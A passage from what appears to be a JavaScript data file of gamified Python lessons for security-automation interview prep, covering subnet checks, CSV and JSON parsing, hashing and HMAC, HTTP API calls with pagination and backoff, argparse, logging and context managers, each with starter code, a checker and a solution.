    hints: [],
    solution: `class TagManager:\n    def __init__(self):\n        self.devices = []\n    def add(self, device):\n        self.devices.append(device)\n    def tag_noncompliant(self):\n        n = 0\n        for d in self.devices:\n            if not d.get("compliant", True):\n                d.setdefault("tags", []).append("quarantine")\n                n += 1\n        return n\n    def report(self):\n        out = {}\n        for d in self.devices:\n            out[d["os"]] = out.get(d["os"], 0) + 1\n        return out\n\ntm = TagManager()\ntm.add({"name": "A", "os": "Windows", "compliant": True})\ntm.add({"name": "B", "os": "Windows", "compliant": False})\ntm.add({"name": "C", "os": "macOS", "compliant": False})\nquarantined = tm.tag_noncompliant()\nrep = tm.report()\nprint(quarantined, rep)`,
  },

  /* ================= WORLD 21: REAL-WORLD PYTHON (interview bridge) ================= */
  {
    id: "r1", world: "w21", title: "Subnets the Right Way (ipaddress)", xp: 70,
    story: `"Is this IP in that network?" is the single most common security-Python chore. Do it with the stdlib, not string tricks.`,
    deepDive: `The <code>ipaddress</code> module turns IPs and CIDRs into real objects you can compare and iterate:
<pre>import ipaddress
net = ipaddress.ip_network("10.0.9.0/24")
ipaddress.ip_address("10.0.9.3") in net     # True
list(net.hosts())[:2]                        # [10.0.9.1, 10.0.9.2]
net.num_addresses                            # 256</pre>
<p>Sort IPs by <b>value</b> with <code>key=ipaddress.ip_address</code> — plain string sort puts ".200" before ".3".</p>`,
    why: `Interviewers love "given a list of IPs and a CIDR, return the ones inside it." Reaching for <code>ipaddress</code> (not <code>startswith</code>) signals you know the stdlib and avoid a classic bug.`,
    keyPoints: [
      "ipaddress.ip_address(x) in ipaddress.ip_network(cidr) is the correct membership test.",
      "Sort IPs with key=ipaddress.ip_address, never as plain strings.",
      "ip_network gives .hosts(), .num_addresses, .broadcast_address for free.",
    ],
    references: [
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
    ],
    concept: `<pre>import ipaddress
ipaddress.ip_address("10.0.9.3") in ipaddress.ip_network("10.0.9.0/24")  # True</pre>`,
    task: `Given <code>ips</code>, build <code>in_mgmt</code> = the IPs inside <code>10.0.9.0/24</code>, sorted by numeric IP value. (Note <code>10.0.90.5</code> only <i>looks</i> like it belongs.)`,
    starter: `import ipaddress\nips = ["10.0.4.15", "10.0.9.3", "10.0.9.200", "192.168.50.7", "10.0.90.5"]\n\n# in_mgmt = ?\n`,
    check: `
if 'in_mgmt' not in globals():
    _feedback = "Create in_mgmt."
elif list(in_mgmt) == ["10.0.9.3", "10.0.9.200"]:
    _passed = True; _feedback = "Correct — real subnet math, and 10.0.90.5 is rightly excluded. 🧮"
else:
    _feedback = f"Expected ['10.0.9.3', '10.0.9.200'], got {list(in_mgmt)}. Filter with ipaddress, then sort key=ipaddress.ip_address."
`,
    hints: ["ip_address(x) in ip_network(cidr) tests membership.", "Sort with key=ipaddress.ip_address so .200 follows .3.", "Filter the list first, then sort with that key."],
    solution: `import ipaddress\nips = ["10.0.4.15", "10.0.9.3", "10.0.9.200", "192.168.50.7", "10.0.90.5"]\n\nnet = ipaddress.ip_network("10.0.9.0/24")\nin_mgmt = sorted([ip for ip in ips if ipaddress.ip_address(ip) in net], key=ipaddress.ip_address)\nprint(in_mgmt)`,
  },
  {
    id: "r2", world: "w21", title: "Parse a Real CSV", xp: 70,
    story: `You'll be handed a CSV export and told "find the problems." Parse it with the <code>csv</code> module, not string splitting.`,
    deepDive: `<code>csv.DictReader</code> reads each row into a dict keyed by the header — robust against quoting and commas-in-fields that <code>split(",")</code> breaks on. Feed it a file object or an in-memory <code>io.StringIO</code>:
<pre>import csv, io
for row in csv.DictReader(io.StringIO(text)):
    row["name"], row["ip"]        # columns by header name</pre>`,
    why: `Real take-homes start with "here's a CSV/JSON dump." Using DictReader (and knowing why not to hand-split) is table stakes.`,
    keyPoints: [
      "csv.DictReader yields one dict per row, keyed by the header line.",
      "Wrap a string in io.StringIO to parse it like a file.",
      "Never hand-split CSV — quoting and embedded commas will bite you.",
    ],
    references: [
      { title: "Python docs — csv", url: "https://docs.python.org/3/library/csv.html" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>import csv, io
rows = list(csv.DictReader(io.StringIO(SAMPLE_CSV)))
rows[0]["name"]   # first device's name</pre>`,
    task: `<code>SAMPLE_CSV</code> (provided by the environment) is raw CSV text with a <code>compliant</code> column. Build <code>noncompliant</code> = the sorted list of device names where <code>compliant</code> is <code>"false"</code>.`,
    starter: `import csv, io\n\n# SAMPLE_CSV is already provided.\n# noncompliant = ?\n`,
    check: `
if 'noncompliant' not in globals():
    _feedback = "Create noncompliant."
elif list(noncompliant) == ["KIOSK-03", "SERVER-09"]:
    _passed = True; _feedback = "Parsed like a real file — DictReader gives you header-keyed dicts. 📄"
else:
    _feedback = f"Expected ['KIOSK-03', 'SERVER-09'], got {list(noncompliant)}."
`,
    hints: ["Wrap SAMPLE_CSV in io.StringIO and pass it to csv.DictReader.", "Each row is a dict: row['compliant'], row['name'].", "Filter rows where compliant == 'false', collect names, sort."],
    solution: `import csv, io\n\nrows = list(csv.DictReader(io.StringIO(SAMPLE_CSV)))\nnoncompliant = sorted(r["name"] for r in rows if r["compliant"] == "false")\nprint(noncompliant)`,
  },
  {
    id: "r3", world: "w21", title: "Parse JSON from an API Dump", xp: 70,
    story: `APIs and SIEM exports speak JSON. Turn the text into Python and pull out what matters.`,
    deepDive: `<code>json.loads(text)</code> parses a JSON string into dicts/lists; <code>json.dumps(obj)</code> goes the other way. Nested data is just dicts and lists — index and comprehend as usual:
<pre>import json
data = json.loads(SAMPLE_JSON)       # {"detections": [ {...}, ... ]}
[d["host"] for d in data["detections"]]</pre>`,
    why: `"Here's a JSON blob of alerts — summarise the high-severity ones" is a stock question. Clean parsing + a comprehension answers it fast.`,
    keyPoints: [
      "json.loads -> Python objects; json.dumps -> string.",
      "Navigate nested JSON with normal dict/list indexing.",
      "Combine with a comprehension + a membership test for filtering.",
    ],
    references: [
      { title: "Python docs — json", url: "https://docs.python.org/3/library/json.html" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>import json
data = json.loads(SAMPLE_JSON)
data["detections"][0]["severity"]</pre>`,
    task: `<code>SAMPLE_JSON</code> (provided) is a JSON string with a <code>detections</code> list. Build <code>urgent</code> = the sorted list of <code>host</code> values whose <code>severity</code> is <code>"high"</code> or <code>"critical"</code>.`,
    starter: `import json\n\n# SAMPLE_JSON is already provided.\n# urgent = ?\n`,
    check: `
if 'urgent' not in globals():
    _feedback = "Create urgent."
elif list(urgent) == ["LAPTOP-01", "SERVER-09"]:
    _passed = True; _feedback = "Triaged straight from JSON. 🧭"
else:
    _feedback = f"Expected ['LAPTOP-01', 'SERVER-09'], got {list(urgent)}."
`,
    hints: ["json.loads(SAMPLE_JSON) gives a dict with a 'detections' list.", "Keep hosts where severity is in ('high', 'critical').", "Collect the hosts, then sort."],
    solution: `import json\n\ndata = json.loads(SAMPLE_JSON)\nurgent = sorted(d["host"] for d in data["detections"] if d["severity"] in ("high", "critical"))\nprint(urgent)`,
  },
  {
    id: "r4", world: "w21", title: "Hash & Verify (hashlib / hmac)", xp: 90,
    story: `Integrity and authenticity are different problems. Hashing proves a file is unchanged; HMAC proves who signed it.`,
    deepDive: `<code>hashlib</code> gives one-way digests (integrity / IOC matching); <code>hmac</code> adds a secret key so only someone with the key could have produced the tag (authenticity):
<pre>import hashlib, hmac
hashlib.sha256(b"data").hexdigest()
hmac.new(key, msg, hashlib.sha256).hexdigest()
hmac.compare_digest(a, b)     # constant-time compare</pre>
<p>Always compare signatures with <code>hmac.compare_digest</code>, never <code>==</code> (timing side-channel).</p>`,
    why: `"How would you verify a webhook / an artifact?" — answering hash vs HMAC, and mentioning constant-time comparison, marks you as security-literate, not just a coder.`,
    keyPoints: [
      "hashlib.sha256(bytes).hexdigest() for integrity / IOC hashes.",
      "hmac.new(key, msg, hashlib.sha256) for keyed authenticity.",
      "Verify with hmac.compare_digest to avoid timing attacks.",
    ],
    references: [
      { title: "Python docs — hashlib", url: "https://docs.python.org/3/library/hashlib.html" },
      { title: "Python docs — hmac", url: "https://docs.python.org/3/library/hmac.html" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>import hashlib, hmac
hashlib.sha256("x".encode()).hexdigest()
hmac.new(b"key", b"msg", hashlib.sha256).hexdigest()</pre>`,
    task: `Set <code>digest</code> = the SHA-256 hex of the UTF-8 bytes of <code>artifact</code>, and <code>sig</code> = the hex HMAC-SHA256 of <code>message</code> keyed by <code>secret</code>.`,
    starter: `import hashlib, hmac\nartifact = "payload.bin"\nmessage = b"transfer:1000"\nsecret = b"s3cr3t-key"\n\n# digest = ?\n# sig = ?\n`,
    check: `
import hashlib as _h, hmac as _hm
_ed = _h.sha256(b"payload.bin").hexdigest()
_es = _hm.new(b"s3cr3t-key", b"transfer:1000", _h.sha256).hexdigest()
if 'digest' not in globals() or 'sig' not in globals():
    _feedback = "Create both digest and sig."
elif digest == _ed and sig == _es:
    _passed = True; _feedback = "Integrity via hash, authenticity via HMAC — the distinction interviewers want. 🔐"
elif digest != _ed:
    _feedback = "digest is off — it's hashlib.sha256 of artifact.encode(), .hexdigest()."
else:
    _feedback = "sig is off — hmac.new(secret, message, hashlib.sha256).hexdigest()."
`,
    hints: ["Encode the string to bytes before hashing: artifact.encode().", "hashlib.sha256(...).hexdigest() for digest.", "hmac.new(secret, message, hashlib.sha256).hexdigest() for sig."],
    solution: `import hashlib, hmac\nartifact = "payload.bin"\nmessage = b"transfer:1000"\nsecret = b"s3cr3t-key"\n\ndigest = hashlib.sha256(artifact.encode()).hexdigest()\nsig = hmac.new(secret, message, hashlib.sha256).hexdigest()\nprint(digest, sig)`,
  },
  {
    id: "r5", world: "w21", title: "Call an HTTP API (requests)", xp: 90,
    story: `Pulling data from a REST API is the backbone of security automation. Here's the real <code>requests</code> shape.`,
    deepDive: `The environment gives you a <code>requests</code> client with the same API as the real library. The non-negotiable pattern:
<pre>resp = requests.get(url, headers=h, params=p, timeout=10)
resp.raise_for_status()      # turn 4xx/5xx into an exception
data = resp.json()           # parsed body</pre>
<p>Always pass a <b>timeout</b> (a hung request shouldn't hang your script), and always <code>raise_for_status()</code> before trusting the body.</p>`,
    why: `The most common mistake juniors make is ignoring status codes and timeouts. Showing both, unprompted, reads as production experience.`,
    keyPoints: [
      "requests.get(url, params=..., headers=..., timeout=...).",
      "raise_for_status() converts HTTP errors into exceptions.",
      ".json() parses the body; always set a timeout.",
    ],
    references: [
      { title: "requests — Quickstart", url: "https://requests.readthedocs.io/en/latest/user/quickstart/" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>resp = requests.get(url, timeout=10)
resp.raise_for_status()
resp.json()["results"]</pre>`,
    task: `GET <code>https://api.example.com/devices</code> using the provided <code>requests</code> client, raise on any HTTP error, and build <code>page1</code> = the list of device <code>name</code>s on the first page.`,
    starter: `# The environment provides a 'requests' client (same API as the real library).\nurl = "https://api.example.com/devices"\n\n# page1 = ?\n`,
    check: `
if 'page1' not in globals():
    _feedback = "Create page1."
elif list(page1) == ["LAPTOP-01", "MACBOOK-07"]:
    _passed = True; _feedback = "Textbook: timeout, raise_for_status, then .json(). 🌐"
else:
    _feedback = f"Expected ['LAPTOP-01', 'MACBOOK-07'], got {list(page1)}. The names live under resp.json()['results']."
`,
    hints: ["requests.get(url, timeout=10) returns a response object.", "Call resp.raise_for_status() before reading the body.", "Device dicts are under resp.json()['results']; pull each 'name'."],
    solution: `url = "https://api.example.com/devices"\n\nresp = requests.get(url, timeout=10)\nresp.raise_for_status()\npage1 = [d["name"] for d in resp.json()["results"]]\nprint(page1)`,
  },
  {
    id: "r6", world: "w21", title: "Follow the Pages", xp: 110,
    story: `APIs cap how much they return per call. Real tools follow the <code>next</code> link until there's nothing left.`,
    deepDive: `Cursor/next-link pagination: each response carries a pointer to the next page (or null when done). Loop until it's falsy:
<pre>url = START
out = []
while url:
    resp = requests.get(url, timeout=10)
    resp.raise_for_status()
    body = resp.json()
    out += body["results"]
    url = body["next"]      # None ends the loop</pre>`,
    why: `A classic bug is grabbing only page 1 and reporting wrong totals. Demonstrating correct pagination (and a terminating condition) is exactly what's being checked.`,
    keyPoints: [
      "Loop while there's a next URL/cursor.",
      "Accumulate results across pages before processing.",
      "The null/empty next is your stop condition — mind the off-by-one.",
    ],
    references: [
      { title: "requests — Quickstart", url: "https://requests.readthedocs.io/en/latest/user/quickstart/" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>while url:
    body = requests.get(url, timeout=10).json()
    out += body["results"]
    url = body["next"]</pre>`,
    task: `The <code>/devices</code> API is paginated — each page has a <code>next</code> URL (or <code>null</code> at the end). Collect <b>every</b> device name, in order, into <code>all_names</code>.`,
    starter: `url = "https://api.example.com/devices"\n\n# all_names = ?  (follow 'next' until it's null)\n`,
    check: `
if 'all_names' not in globals():
    _feedback = "Create all_names."
elif list(all_names) == ["LAPTOP-01", "MACBOOK-07", "SERVER-09", "PHONE-07", "KIOSK-03"]:
    _passed = True; _feedback = "All 5 across 3 pages — pagination done right. 📑"
else:
    _feedback = f"Expected 5 names across pages, got {list(all_names)}. Loop while body['next'] is truthy."
`,
    hints: ["Start with the first URL and loop while it's truthy.", "Each response: add body['results'] names, then set url = body['next'].", "When next is None, the loop ends."],
    solution: `url = "https://api.example.com/devices"\n\nall_names = []\nwhile url:\n    resp = requests.get(url, timeout=10)\n    resp.raise_for_status()\n    body = resp.json()\n    all_names += [d["name"] for d in body["results"]]\n    url = body["next"]\nprint(all_names)`,
  },
  {
    id: "r7", world: "w21", title: "Survive Rate Limits (retry + backoff)", xp: 120,
    story: `Real APIs throw <code>429 Too Many Requests</code>. A robust client backs off and retries instead of crashing.`,
    deepDive: `On a 429 (or 5xx), wait and retry with <b>exponential backoff</b> — doubling the delay each attempt — ideally plus random jitter so clients don't retry in lockstep:
<pre>for attempt in range(5):
    resp = requests.get(url, timeout=10)
    if resp.status_code == 200:
        break
    delay = 2 ** attempt          # 1, 2, 4, 8 ... (time.sleep(delay) in real code)</pre>
<p>Cap the attempts so a permanently-broken endpoint can't loop forever.</p>`,
    why: `"How do you handle throttling?" is a standard API question. Exponential backoff + jitter + a retry cap is the expected answer, and showing it in code seals it.`,
    keyPoints: [
      "Retry on 429/5xx, give up after a capped number of attempts.",
      "Exponential backoff: delay = 2 ** attempt (add jitter in production).",
      "Stop immediately on success.",
    ],
    references: [
      { title: "MDN — HTTP 429", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/429" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `<pre>for attempt in range(5):
    resp = requests.get(url, timeout=10)
    if resp.status_code == 200:
        break
    delay = 2 ** attempt</pre>`,
    task: `The <code>/flaky</code> endpoint returns <code>429</code> twice, then <code>200</code>. Call it up to 5 times, backing off on 429; set <code>result</code> = the final JSON and <code>attempts</code> = how many calls it took.`,
    starter: `url = "https://svc.example.com/flaky"\n\n# result = ?\n# attempts = ?\n`,
    check: `
if 'result' not in globals() or 'attempts' not in globals():
    _feedback = "Create both result and attempts."
elif isinstance(result, dict) and result.get("ok") is True and attempts == 3:
    _passed = True; _feedback = "Backed off through two 429s and succeeded on the third. Resilient. ♻️"
else:
    _feedback = f"Expected result['ok'] True after attempts == 3. Got attempts={globals().get('attempts')}, result={globals().get('result')}."
`,
    hints: ["Loop up to 5 times; break when status_code == 200.", "On a non-200, compute delay = 2 ** attempt (you'd time.sleep it for real).", "Count each call in attempts; store resp.json() in result on success."],
    solution: `url = "https://svc.example.com/flaky"\n\nresult = None\nattempts = 0\nfor attempt in range(5):\n    resp = requests.get(url, timeout=10)\n    attempts += 1\n    if resp.status_code == 200:\n        result = resp.json()\n        break\n    delay = 2 ** attempt  # time.sleep(delay) in real code\nprint(result, attempts)`,
  },
  {
    id: "r8", world: "w21", title: "Fix the Bug", xp: 100,
    story: `Interviews love "this script gives the wrong answer — fix it." Read the code, find the flawed assumption, repair it.`,
    deepDive: `The function below decides subnet membership with a <b>string prefix</b>. That feels right but is wrong: the prefix <code>"10.0.9"</code> also matches <code>"10.0.90.5"</code>, which is <i>not</i> in <code>10.0.9.0/24</code>. The fix is real subnet math with <code>ipaddress</code>.
<p>Debugging method: find the smallest input that breaks it, understand <i>why</i>, then replace the flawed logic — don't paper over it.</p>`,
    why: `Reading and repairing unfamiliar code under light pressure is a core on-the-job and interview skill — often more telling than writing from a blank page.`,
    keyPoints: [
      "String prefixes are not subnet math (10.0.9 matches 10.0.90.x).",
      "Correct membership is ipaddress.ip_address(ip) in ipaddress.ip_network(cidr).",
      "Fix the root cause; keep the given assertions intact.",
    ],
    references: [
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
    ],
    concept: `The buggy check uses <code>ip.startswith(prefix)</code>. Replace its body with a real <code>ipaddress</code> membership test so both assertions below come out right.`,
    task: `Fix <code>in_subnet</code> so that <code>check_a</code> is <code>True</code> and <code>check_b</code> is <code>False</code>. Leave the two check lines exactly as they are.`,
    starter: `import ipaddress\n\ndef in_subnet(ip, cidr):\n    # BUG: string prefix matching is not subnet math\n    prefix = cidr.split("/")[0].rsplit(".", 1)[0]\n    return ip.startswith(prefix)\n\ncheck_a = in_subnet("10.0.9.200", "10.0.9.0/24")   # should be True\ncheck_b = in_subnet("10.0.90.5", "10.0.9.0/24")    # should be False\n`,
    check: `
if 'check_a' not in globals() or 'check_b' not in globals():
    _feedback = "Keep check_a and check_b."
elif check_a is True and check_b is False:
    _passed = True; _feedback = "Fixed — string prefixes lie, ipaddress doesn't. 🐞→✅"
else:
    _feedback = f"Not yet: check_a should be True (got {globals().get('check_a')}), check_b should be False (got {globals().get('check_b')})."
`,
    hints: ["Find the breaking input: '10.0.90.5' starts with '10.0.9' but isn't in the /24.", "Membership is ipaddress.ip_address(ip) in ipaddress.ip_network(cidr).", "Replace only the body of in_subnet; leave the check lines."],
    solution: `import ipaddress\n\ndef in_subnet(ip, cidr):\n    return ipaddress.ip_address(ip) in ipaddress.ip_network(cidr)\n\ncheck_a = in_subnet("10.0.9.200", "10.0.9.0/24")   # should be True\ncheck_b = in_subnet("10.0.90.5", "10.0.9.0/24")    # should be False\nprint(check_a, check_b)`,
  },
  {
    id: "r9", world: "w21", title: "Capstone: Risk Report from Scratch", xp: 200,
    story: `No scaffolding this time — a mini take-home. Combine everything: parse data, do IP and date logic, emit a JSON report.`,
    deepDive: `This is how an interview challenge feels: a plain-English brief, a blank editor, and a definition of "done." Break it down — parse the CSV, test each host against the rule, collect names, serialise the result.`,
    why: `Chaining several skills into one correct, self-checked script under a brief is exactly what separates "knows Python" from "can do the job."`,
    keyPoints: [
      "Decompose a brief into parse -> filter -> transform -> output.",
      "Reuse the right stdlib: csv, ipaddress, datetime, json.",
      "Produce machine-readable output (JSON), not just prints.",
    ],
    references: [
      { title: "Python docs — datetime.strptime", url: "https://docs.python.org/3/library/datetime.html#strftime-and-strptime-behavior" },
      { title: "Real Python — the requests library", url: "https://realpython.com/python-requests/" },
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
    ],
    concept: `You have <code>SAMPLE_CSV</code> (name, ip, last_seen, compliant) and <code>today</code>. Decide risk, then serialise with <code>json.dumps</code>.`,
    task: `Parse <code>SAMPLE_CSV</code>. A host is <b>at risk</b> if its IP is inside <code>10.0.9.0/24</code> <b>and</b> (it is non-compliant <b>or</b> its <code>last_seen</code> is more than 60 days before <code>today</code>). Build <code>at_risk</code> = the sorted list of at-risk host names, and <code>report_json</code> = a JSON string <code>{"at_risk": [...], "count": N}</code>.`,
    starter: `import csv, io, json, ipaddress\nfrom datetime import date, datetime\ntoday = date(2026, 11, 13)\n\n# SAMPLE_CSV is provided. Build at_risk and report_json from scratch.\n`,
    check: `
import json as _j
if 'at_risk' not in globals() or 'report_json' not in globals():
    _feedback = "Create both at_risk and report_json."
else:
    try:
        _rj = _j.loads(report_json)
    except Exception:
        _rj = None
    if list(at_risk) == ["KIOSK-03", "SERVER-09"] and _rj and _rj.get("count") == 2 and sorted(_rj.get("at_risk", [])) == ["KIOSK-03", "SERVER-09"]:
        _passed = True; _feedback = "🏆 Capstone cleared — parsed real data, applied subnet + date rules, and emitted a JSON report. That's an interview take-home, done."
    else:
        _feedback = f"Expected at_risk ['KIOSK-03', 'SERVER-09'] and a JSON report with count 2. Got at_risk={list(globals().get('at_risk', []))}."
`,
    hints: ["Loop csv.DictReader rows; keep only IPs in ipaddress.ip_network('10.0.9.0/24').", "Parse last_seen with datetime.strptime(r['last_seen'], '%Y-%m-%d').date(); stale = (today - seen).days > 60.", "A host is at risk if compliant == 'false' OR stale; then json.dumps({'at_risk': sorted(names), 'count': len(names)})."],
    solution: `import csv, io, json, ipaddress\nfrom datetime import date, datetime\ntoday = date(2026, 11, 13)\n\nnet = ipaddress.ip_network("10.0.9.0/24")\nat_risk = []\nfor r in csv.DictReader(io.StringIO(SAMPLE_CSV)):\n    if ipaddress.ip_address(r["ip"]) in net:\n        seen = datetime.strptime(r["last_seen"], "%Y-%m-%d").date()\n        stale = (today - seen).days > 60\n        if r["compliant"] == "false" or stale:\n            at_risk.append(r["name"])\nat_risk = sorted(at_risk)\nreport_json = json.dumps({"at_risk": at_risk, "count": len(at_risk)})\nprint(report_json)`,
  },

  /* ================= WORLD 22: PYTHON AT WORK (stdlib + tooling) ================= */
  {
    id: "q1", world: "w22", title: "Build a CLI (argparse)", xp: 80,
    story: `Scripts become tools when they take arguments. <code>argparse</code> is how real security tooling parses the command line.`,
    deepDive: `<code>argparse</code> builds a parser, validates types, supplies defaults, and generates <code>--help</code> for free:
<pre>import argparse
p = argparse.ArgumentParser()
p.add_argument("--host", required=True)
p.add_argument("--limit", type=int, default=10)
p.add_argument("--verbose", action="store_true")
ns = p.parse_args()          # reads sys.argv; or pass a list to test
ns.host, ns.limit, ns.verbose</pre>
<p>Dashes become underscores (<code>--max-age</code> → <code>ns.max_age</code>). Pass a list to <code>parse_args([...])</code> to test without a real shell.</p>`,
    why: `"Turn this script into a usable tool" is a common follow-up. argparse (types, defaults, required, store_true) shows you build things others can run, not just one-off snippets.`,
    keyPoints: [
      "add_argument with type=, default=, required=, action='store_true'.",
      "parse_args() reads sys.argv; parse_args([...]) is how you unit-test it.",
      "--flag-name is read as ns.flag_name.",
    ],
    references: [
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>p = argparse.ArgumentParser()
p.add_argument("--limit", type=int, default=10)
ns = p.parse_args(["--limit", "5"])   # ns.limit == 5</pre>`,
    task: `Build a parser with <code>--host</code> (required) and <code>--limit</code> (int, default 10). Parse the provided <code>argv</code> list and set <code>host</code> and <code>limit</code> from it.`,
    starter: `import argparse\nargv = ["--host", "dc-01", "--limit", "25"]\n\n# parser = ... ; ns = parser.parse_args(argv)\n# host = ? ; limit = ?\n`,
    check: `
if 'host' not in globals() or 'limit' not in globals():
    _feedback = "Create host and limit from the parsed args."
elif host == "dc-01" and limit == 25 and isinstance(limit, int):
    _passed = True; _feedback = "A real CLI tool — typed, defaulted, testable. 🛠️"
else:
    _feedback = f"Expected host 'dc-01' and limit 25 (int). Got host={globals().get('host')!r}, limit={globals().get('limit')!r}."
`,
    hints: ["add_argument('--host', required=True) and add_argument('--limit', type=int, default=10).", "parse_args(argv) returns a namespace; read ns.host and ns.limit.", "type=int makes limit a real integer, not the string '25'."],
    solution: `import argparse\nargv = ["--host", "dc-01", "--limit", "25"]\n\nparser = argparse.ArgumentParser()\nparser.add_argument("--host", required=True)\nparser.add_argument("--limit", type=int, default=10)\nns = parser.parse_args(argv)\nhost = ns.host\nlimit = ns.limit\nprint(host, limit)`,
  },
  {
    id: "q2", world: "w22", title: "Log It, Don't Print It", xp: 80,
    story: `<code>print</code> is for humans at a terminal. <code>logging</code> is for software — levels, routing, timestamps, and no secrets by accident.`,
    deepDive: `The <code>logging</code> module separates <i>what</i> you record from <i>where</i> it goes and <i>which</i> levels you keep:
<pre>import logging
log = logging.getLogger("audit")
log.addHandler(logging.StreamHandler())   # or FileHandler(...)
log.setLevel(logging.INFO)
log.info("scan started"); log.warning("host unreachable")</pre>
<p>Levels: DEBUG &lt; INFO &lt; WARNING &lt; ERROR &lt; CRITICAL. In production you route logs to files/SIEM, raise the level to cut noise, and <b>never log secrets or tokens</b>.</p>`,
    why: `Senior interviews probe observability: "how would you make this script debuggable in prod?" The answer is structured logging with levels — plus the security note of never logging credentials.`,
    keyPoints: [
      "getLogger(name) + a handler + setLevel; log.info/warning/error.",
      "Levels let you keep signal and drop noise without code changes.",
      "Never log secrets, tokens, or full PII.",
    ],
    references: [
      { title: "Python docs — logging", url: "https://docs.python.org/3/library/logging.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>log = logging.getLogger("audit")
log.addHandler(logging.StreamHandler(buf))
log.setLevel(logging.INFO)
log.warning("host unreachable")</pre>`,
    task: `A <code>buf</code> (StringIO) and a logger are provided. Attach a <code>StreamHandler(buf)</code>, set level to INFO, log one <code>info</code> and one <code>warning</code> message, then set <code>count</code> = the number of non-empty log lines captured in <code>buf</code>.`,
    starter: `import logging, io\nbuf = io.StringIO()\nlog = logging.getLogger("audit")\nlog.handlers.clear()\n\n# add StreamHandler(buf), set INFO, log info + warning, set count\n`,
    check: `
if 'count' not in globals():
    _feedback = "Create count."
elif count == 2 and "unreachable" in buf.getvalue():
    _passed = True; _feedback = "Structured logging, not stray prints — that's production-ready. 📋"
else:
    _feedback = f"Expected 2 captured lines including a warning. Got count={globals().get('count')!r}."
`,
    hints: ["log.addHandler(logging.StreamHandler(buf)); log.setLevel(logging.INFO).", "log.info(...) and log.warning(...).", "count = number of non-empty lines in buf.getvalue().splitlines()."],
    solution: `import logging, io\nbuf = io.StringIO()\nlog = logging.getLogger("audit")\nlog.handlers.clear()\n\nlog.addHandler(logging.StreamHandler(buf))\nlog.setLevel(logging.INFO)\nlog.info("scan started")\nlog.warning("host unreachable")\ncount = len([l for l in buf.getvalue().splitlines() if l.strip()])\nprint(count)`,
  },
  {
    id: "q3", world: "w22", title: "Guarantee Cleanup (context managers)", xp: 90,
    story: `Files, connections, and locks must be released even when code blows up. That's what <code>with</code> and context managers guarantee.`,
    deepDive: `A context manager runs setup on enter and teardown on exit — <b>even if the block raises</b>. You use them constantly (<code>with open(...) as f</code>) and can write your own with <code>@contextmanager</code>:
<pre>from contextlib import contextmanager
@contextmanager
def audit_run(events):
    events.append("start")
    try:
        yield
    finally:
        events.append("end")   # always runs</pre>
<p>The <code>finally</code> is the point: cleanup is guaranteed. This is how you avoid leaked file handles, sockets, and DB connections.</p>`,
    why: `"What happens to that open file if the function throws?" The right answer — a context manager guarantees release — separates people who've shipped resource-handling code from those who haven't.`,
    keyPoints: [
      "with ... as ...: runs teardown even on exceptions.",
      "Write your own with @contextmanager: setup, yield, teardown in finally.",
      "Prevents leaked files/sockets/connections.",
    ],
    references: [
      { title: "Python docs — contextlib", url: "https://docs.python.org/3/library/contextlib.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>@contextmanager
def audit_run(events):
    events.append("start")
    try:
        yield
    finally:
        events.append("end")</pre>`,
    task: `Write a context manager <code>audit_run()</code> that appends <code>"start"</code> to the provided <code>events</code> list on enter and ALWAYS appends <code>"end"</code> on exit. Run it with a body that <code>raise</code>s, catch the error, and leave <code>events == ["start", "end"]</code>.`,
    starter: `from contextlib import contextmanager\nevents = []\n\n# define audit_run(); use it with a body that raises; catch the error\n`,
    check: `
if 'events' not in globals():
    _feedback = "Keep the events list."
elif list(events) == ["start", "end"]:
    _passed = True; _feedback = "Cleanup guaranteed even through an exception. That's the whole point of 'with'. 🧹"
else:
    _feedback = f"Expected events ['start', 'end'] (end must run even when the body raises). Got {list(globals().get('events', []))}."
`,
    hints: ["Decorate with @contextmanager; append 'start', then yield, then append 'end' in a finally.", "Wrap the 'with' in try/except so the raised error doesn't stop the script.", "The finally block is what guarantees 'end' runs."],
    solution: `from contextlib import contextmanager\nevents = []\n\n@contextmanager\ndef audit_run():\n    events.append("start")\n    try:\n        yield\n    finally:\n        events.append("end")\n\ntry:\n    with audit_run():\n        raise ValueError("boom")\nexcept ValueError:\n    pass\nprint(events)`,
  },
  {
    id: "q4", world: "w22", title: "itertools & functools", xp: 90,
